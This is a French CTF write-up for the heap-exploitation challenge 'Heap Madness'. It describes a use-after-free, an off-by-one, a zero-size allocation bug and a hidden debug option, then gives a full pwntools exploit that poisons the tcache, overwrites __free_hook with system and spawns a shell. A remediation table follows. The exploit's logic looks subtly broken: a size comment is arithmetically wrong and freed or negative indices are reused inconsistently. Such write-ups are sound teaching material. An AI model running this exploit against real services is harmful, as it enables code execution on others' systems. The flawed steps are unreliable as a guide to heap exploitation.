# Heap Madness

| Champ | Valeur |
|-------|--------|
| **Catégorie** | PWN |
| **Points** | 450 |
| **Difficulté** | MEDIUM |
| **Auteur** | 610s |

## Description

Allocateur de heap custom exposant un menu à 4 options. Le binaire accumule **quatre vulnérabilités** qui se combinent pour permettre une exécution de code arbitraire via corruption de `__free_hook`.

## Vulnérabilités identifiées

| # | Type | Description |
|---|------|-------------|
| 1 | **Integer underflow** | Allouer un chunk de taille 0 ne déclenche pas d'erreur |
| 2 | **Off-by-one** | Vérification `<=` au lieu de `<` dans le check de taille |
| 3 | **Use-After-Free (UAF)** | Le pointeur n'est pas mis à zéro après `free()` |
| 4 | **Backdoor cachée** | L'option `1337` n'est pas listée mais retourne une réponse différente |

## Reconnaissance

```bash
# Connexion au service
nc ctf.ndh.local <PORT>
# Menu :
# 1. Alloc
# 2. Free
# 3. Edit
# 4. View
# → tester l'option 1337 → réponse différente (debug mode)

# Allouer un chunk de taille 0 → pas d'erreur → underflow confirmé
# Allouer 7 chunks de taille 0x100 → remplir le tcache
# Désassembler avec pwndbg : checksec
```

```bash
checksec --file=./heap_madness
# Arch:     amd64-64-little
# RELRO:    Partial RELRO
# Stack:    Canary found
# NX:       NX enabled
# PIE:      No PIE
# ASLR:     enabled (via /proc/sys/kernel/randomize_va_space)
```

PIE désactivé → adresses du binaire fixes. GOT accessible en écriture (Partial RELRO).

## Exploitation

```python
#!/usr/bin/env python3
"""
Exploit - Heap Madness (NDH CTF)
Tcache poisoning via off-by-one + UAF → __free_hook → system("/bin/sh")
"""

from pwn import *

# Adresses fixes (PIE désactivé)
FREE_HOOK_OFFSET = 0x3ed8e8   # offset dans libc (à ajuster selon la version)
SYSTEM_OFFSET    = 0x55410    # offset system() dans libc

elf  = ELF('./heap_madness')
libc = ELF('./libc.so.6')   # version récupérée sur le serveur

def alloc(p, size, data=b''):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'size: ', str(size).encode())
    if data:
        p.sendlineafter(b'data: ', data)

def free(p, idx):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'idx: ', str(idx).encode())

def edit(p, idx, data):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'idx: ', str(idx).encode())
    p.sendafter(b'data: ', data)

def view(p, idx):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'idx: ', str(idx).encode())
    return p.recvline()

p = remote('ctf.ndh.local', 1337)

# === Étape 1 : remplir le tcache (7 chunks) ===
for i in range(7):
    alloc(p, 0x100)

# === Étape 2 : allouer chunks cibles + guard ===
alloc(p, 0x100)   # idx 7 - victime off-by-one
alloc(p, 0x100)   # idx 8 - cible pour le leak
alloc(p, 0x20)    # idx 9 - guard (empêche la fusion avec top chunk)

# === Étape 3 : vider le tcache ===
for i in range(7):
    free(p, i)

# === Étape 4 : off-by-one pour corrompre la taille du chunk 8 ===
free(p, 7)
free(p, 8)
alloc(p, 0x100)   # idx 7 réalloué
# Écrire 0x100 octets + 1 byte débordant → corrompre size du chunk suivant
# 0x41 = 0x140 & ~1 (bit PREV_INUSE à 1) → le chunk 8 passe pour 0x140
edit(p, 0, b'A' * 0x100 + b'\x41')

# === Étape 5 : libérer dans unsorted bin → leak libc ===
alloc(p, 0x130)   # chevauche chunk 8
free(p, 1)        # → chunk 0x140 dans unsorted bin
libc_leak = u64(view(p, 7)[:8])   # fd de l'unsorted bin = main_arena + offset
libc_base = libc_leak - libc.sym['main_arena'] - 96
log.success(f'libc base @ {hex(libc_base)}')

# === Étape 6 : tcache poisoning → __free_hook → system ===
free_hook = libc_base + FREE_HOOK_OFFSET
system    = libc_base + SYSTEM_OFFSET
log.info(f'__free_hook @ {hex(free_hook)}')
log.info(f'system      @ {hex(system)}')

alloc(p, 0x100)   # idx courante
edit(p, 0, p64(free_hook))   # corrompre fd du tcache → pointe sur __free_hook

alloc(p, 0x100)   # consommer l'entrée corrompue
alloc(p, 0x100)   # → allocation sur __free_hook

edit(p, -1, p64(system))   # écrire system dans __free_hook

# === Étape 7 : déclencher system("/bin/sh") ===
alloc(p, 0x20)
edit(p, -1, b'/bin/sh\x00')
free(p, -1)       # → system("/bin/sh")

p.interactive()
```

## Remédiation

| Vulnérabilité | Correctif |
|---------------|-----------|
| UAF | Mettre le pointeur à `NULL` après `free()` ; vérifier `active` avant tout accès |
| Off-by-one | Remplacer `size <= MAX` par `size < MAX` |
| Integer underflow | Cast explicite en `unsigned` + vérification `size > 0` avant allocation |
| Backdoor debug | Supprimer l'option `1337` du binaire de production |

## Outils utilisés

- `pwntools`
- `pwndbg` / GEF
- `libc-database` (identifier la version de libc)

## Flag

```text
NDH{...}
```
